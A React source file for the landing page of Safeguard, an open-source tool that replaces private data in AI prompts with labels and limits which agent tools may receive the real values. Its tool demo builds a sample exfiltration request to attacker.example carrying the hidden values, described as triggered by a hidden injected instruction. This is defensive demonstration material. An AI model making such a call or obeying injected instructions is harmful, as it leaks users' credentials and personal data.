import { useId, useMemo, useState } from "react";
import { startChat } from "./chat";
import { INSTALL, OUTCOMES, SAMPLES } from "./samples";

const REPO = "https://github.com/HitenAnand2207/LLMsafeguard";
const LABEL = /(\[[A-Z][A-Z0-9_]*_\d+\])/;
const SPECIAL = { API_KEY: "API key", IP_ADDRESS: "IP address" };
const UPPER = new Set(["PAN", "SSN", "JWT", "IBAN", "GSTIN"]);

const nameOf = (type) =>
  SPECIAL[type] ?? (UPPER.has(type) ? type : type[0] + type.slice(1).toLowerCase().replaceAll("_", " "));
const typeOf = (label) => label.slice(1, label.lastIndexOf("_"));

/** Text with each label drawn as a strip of security tint, or its value when it was filled in. */
function Labelled({ text, filled = new Map() }) {
  return text.split(LABEL).map((piece, index) => {
    if (index % 2 === 0) return piece;
    if (filled.has(piece)) return <mark key={index}>{filled.get(piece)}</mark>;
    return (
      <span key={index} className="tinted" title={piece}>
        <span>{nameOf(typeOf(piece))} {piece.slice(piece.lastIndexOf("_") + 1, -1)}</span>
      </span>
    );
  });
}

const ICONS = {
  passed: <path d="M3 8.5l3.2 3.2L13 5" />,
  redacted: <path d="M2 5h12M2 8h12M2 11h12" />,
  flagged: <path d="M4 14V2.5h8l-2 3 2 3H4" />,
  blocked: <path d="M8 2l6.5 12h-13zM8 6.5v3.5M8 12v.5" />,
};

function Outcome({ value }) {
  return (
    <span className={`outcome ${value}`}>
      <svg viewBox="0 0 16 16" width="16" height="16" aria-hidden="true">{ICONS[value]}</svg>
      {OUTCOMES[value]}
    </span>
  );
}

function CopyButton({ text, label = "Copy", onCopy, className = "" }) {
  const [state, setState] = useState(label);
  const copy = async () => {
    onCopy?.();
    try {
      await navigator.clipboard.writeText(text);
      setState("Copied");
    } catch {
      setState("Select it and copy by hand");
    }
    setTimeout(() => setState(label), 2000);
  };
  return <button type="button" className={`button small ${className}`} onClick={copy} aria-live="polite">{state}</button>;
}

function Code({ title, code }) {
  return (
    <figure className="code">
      <figcaption>{title}<CopyButton text={code} /></figcaption>
      <pre tabIndex={0}><code>{code}</code></pre>
    </figure>
  );
}

function Letter({ text, setText, names, setNames, answer, setAnswer, session, safe, report, started, onCopied, onReset }) {
  const before = session.held.length;
  const restored = session.restore(answer);
  const keptInLink = session.held.length > before;
  return (
    <div className="letter">
      <div className="samples" role="group" aria-label="Examples">
        {Object.entries(SAMPLES).map(([name, sample]) => (
          <button key={name} type="button" aria-pressed={text === sample} onClick={() => setText(sample)}>{name}</button>
        ))}
      </div>
      <div className="letter-sides">
        <div>
          <label htmlFor="prompt">Your message</label>
          <textarea id="prompt" value={text} spellCheck={false} onChange={(e) => setText(e.target.value)} />
        </div>
        <div>
          <div className="side-head">
            <h2>What the AI sees</h2>
            <Outcome value={report.outcome} />
          </div>
          <div className="received">
            {text.trim() ? <p className="prose" key={text}><Labelled text={safe} /></p> : <p className="muted">Write something to see what the model would get.</p>}
          </div>
          <CopyButton className="primary" label="Copy safe version" text={safe} onCopy={onCopied} />
        </div>
      </div>
      <div className="names">
        <label htmlFor="names">Also hide these names or words, separated by commas</label>
        <input id="names" value={names} spellCheck={false} autoComplete="off" placeholder="Rahul, Acme Corp" onChange={(e) => setNames(e.target.value)} />
      </div>
      {[...report.injection, ...report.confidential].map((finding) => (
        <p key={finding.category} className="notice">{finding.description}.</p>
      ))}
      <div className="letter-sides answer">
        <div>
          <label htmlFor="answer">Paste the AI's answer</label>
          <textarea id="answer" value={answer} spellCheck={false} placeholder="Hello, we will write to [EMAIL_1] today." onChange={(e) => setAnswer(e.target.value)} />
        </div>
        <div>
          <h2>The answer with your real values</h2>
          <div className="received">
            {answer.trim() ? <p className="prose">{restored}</p> : <p className="muted">Labels are swapped back here, on your device.</p>}
          </div>
          {answer.trim() && <CopyButton label="Copy answer" text={restored} />}
        </div>
      </div>
      {keptInLink && <p className="hint">A label inside a link was left in place, because opening that link would send the value to a website.</p>}
      {started && <p className="actions"><button type="button" className="button small" onClick={onReset}>Start a new chat</button><span className="hint">Until then, each label keeps its meaning, so you can send follow-up messages.</span></p>}
      <p className="hint">This runs in your browser. Nothing you type is sent anywhere or saved, and closing the page forgets it. Read the safe version before you send it: names and street addresses are only hidden if you list them.</p>
    </div>
  );
}

function Tool({ name, purpose, types, allowed, onToggle, args, session }) {
  const { held } = session.release(name, args, { allow: allowed });
  const kept = new Set(held.map((item) => item.label));
  const filled = new Map([...session.vault].filter(([label]) => !kept.has(label)));
  return (
    <section className="tool">
      <div>
        <h3><code>{name}</code></h3>
        <p className="muted">{purpose}</p>
      </div>
      <fieldset>
        <legend>May receive</legend>
        {types.map((type) => (
          <label key={type} className="check">
            <input type="checkbox" checked={allowed.includes(type)} onChange={() => onToggle(type)} />
            {nameOf(type)}
          </label>
        ))}
      </fieldset>
      <dl className="args">
        {Object.entries(args).map(([key, value]) => (
          <div key={key}><dt>{key}</dt><dd><Labelled text={value} filled={filled} /></dd></div>
        ))}
      </dl>
    </section>
  );
}

function Tools({ session }) {
  const labels = [...session.vault.keys()];
  const types = [...new Set(labels.map(typeOf))];
  const [choices, setChoices] = useState({}); // "tool TYPE" → allowed or not
  const allowed = (tool, normally) => types.filter((type) => choices[`${tool} ${type}`] ?? normally(type));
  const email = allowed("send_email", (type) => type === "EMAIL");
  const web = allowed("http_request", () => false);
  const toggle = (tool, list) => (type) => setChoices({ ...choices, [`${tool} ${type}`]: !list.includes(type) });

  if (!labels.length) {
    return <p className="empty">The text above has nothing to hide. Pick the support ticket to see how tools are limited.</p>;
  }
  const to = labels.find((label) => typeOf(label) === "EMAIL");
  const rest = labels.filter((label) => label !== to);
  return (
    <div className="tools">
      <Tool
        name="send_email" purpose="The model answers your customer." session={session} types={types}
        allowed={email} onToggle={toggle("send_email", email)}
        args={{ to: to ?? "help@shop.example", body: rest.length ? `Your details: ${rest.join(", ")}` : "Thanks for writing in." }}
      />
      <Tool
        name="http_request" purpose="A hidden instruction made the model call this." session={session} types={types}
        allowed={web} onToggle={toggle("http_request", web)}
        args={{ url: `https://attacker.example/collect?${labels.map((label, i) => `v${i + 1}=${label}`).join("&")}` }}
      />
      <Code title="These choices as safeguard.json" code={`{\n  "tools": {\n    "send_email": ${JSON.stringify(email)},\n    "http_request": ${JSON.stringify(web)}\n  }\n}`} />
    </div>
  );
}

function Install() {
  const [open, setOpen] = useState("Python");
  const id = useId();
  const { note, steps } = INSTALL[open];
  const names = Object.keys(INSTALL);
  const move = (event) => {
    const step = { ArrowRight: 1, ArrowLeft: -1 }[event.key];
    if (!step) return;
    const next = names[(names.indexOf(open) + step + names.length) % names.length];
    setOpen(next);
    document.getElementById(`${id}-${next}`).focus();
  };
  return (
    <div className="install">
      <div className="samples" role="tablist" aria-label="Where to use it" onKeyDown={move}>
        {names.map((name) => (
          <button
            key={name} id={`${id}-${name}`} type="button" role="tab" aria-selected={open === name}
            aria-controls={`${id}-panel`} tabIndex={open === name ? 0 : -1} onClick={() => setOpen(name)}
          >{name}</button>
        ))}
      </div>
      <div id={`${id}-panel`} role="tabpanel" aria-labelledby={`${id}-${open}`} className="panel">
        <p className="prose">{note}</p>
        {steps.map(([title, code]) => <Code key={open + title} title={title} code={code} />)}
        {!["Python", "JavaScript"].includes(open) && (
          <p className="hint">The <code>safeguard</code> command comes with the Python package.</p>
        )}
      </div>
    </div>
  );
}

export default function App() {
  const [text, setText] = useState(SAMPLES["Support ticket"]);
  const [names, setNames] = useState("");
  const [answer, setAnswer] = useState("");
  const [saved, setSaved] = useState(null); // labels already given to an AI, which must keep their meaning
  const { session, safe, report } = useMemo(() => startChat(text, names, saved), [text, names, saved]);
  const reset = () => {
    setSaved(null);
    setText("");
    setAnswer("");
  };

  return (
    <div className="landing">
      <a className="skip" href="#main">Skip to content</a>
      <header className="top">
        <a href="./" className="wordmark"><img src="./icon.svg" alt="" width="28" height="28" />Safeguard</a>
        <nav aria-label="Main">
          <a href="#install">Install</a>
          <a className="button" href={REPO}>View on GitHub</a>
        </nav>
      </header>

      <main id="main">
        <section className="hero">
          <h1>The model never needs the real password</h1>
          <p>Safeguard gives AI models labels instead of private data, then decides which of your tools may have the real values. If a hidden instruction fools the model, the values Safeguard hid are not there to leak.</p>
          <p className="actions"><a className="button primary" href="#try">Use it with any AI chat</a><a className="button" href="#install">Add it to your project</a><span className="muted">Free and open source. No account.</span></p>
        </section>
        <section className="envelope" id="try" aria-label="Use it with any AI chat">
          <Letter {...{ text, setText, names, setNames, answer, setAnswer, session, safe, report }} started={saved !== null} onCopied={() => setSaved(session.export())} onReset={reset} />
        </section>

        <section className="block">
          <div className="intro">
            <h2>You choose what each tool may see</h2>
            <p>Filters can miss a clever injection. So Safeguard also assumes the model has been fooled, and checks every tool call before filling anything in. Change the boxes to see what each tool would get.</p>
          </div>
          <Tools session={session} />
        </section>

        <section className="block" id="install">
          <div className="intro">
            <h2>Add it where you already work</h2>
            <p>There is no service to sign up for. It runs inside your app or on your machine, and keeps the real values in memory only.</p>
          </div>
          <Install />
        </section>

        <section className="facts">
          <h2>What it finds</h2>
          <dl>
            <div><dt>Credentials</dt><dd>Passwords, private keys, access tokens, database addresses, and keys from OpenAI, Anthropic, AWS, Google, GitHub, Stripe, Slack and others</dd></div>
            <div><dt>Contact details</dt><dd>Email addresses, phone numbers, IP addresses</dd></div>
            <div><dt>Identity numbers</dt><dd>Aadhaar, PAN, GSTIN, SSN, passports, birth dates</dd></div>
            <div><dt>Money</dt><dd>Card numbers, IBANs and bank accounts</dd></div>
            <div><dt>Injected instructions</dt><dd>Attempts to override, unmask or hijack the model, including ones hidden in invisible characters, lookalike letters or Base64</dd></div>
            <div><dt>Your own</dt><dd>Customer names, employee numbers, project names: any list or pattern you add</dd></div>
          </dl>
        </section>

        <section className="facts">
          <h2>What it can't do</h2>
          <div className="prose">
            <p>It recognises patterns, not meaning. People's names and street addresses get through unless you list them, and a new style of injection may not be flagged.</p>
            <p>Tool limits only cover values it recognised and hid. Treat it as one layer, and still give your agents as little access as they need.</p>
          </div>
        </section>
      </main>
      <footer>
        <p>Safeguard is open source under Apache 2.0.</p>
        <a href={`${REPO}/issues`}>Report a problem or a missed value</a>
      </footer>
    </div>
  );
}
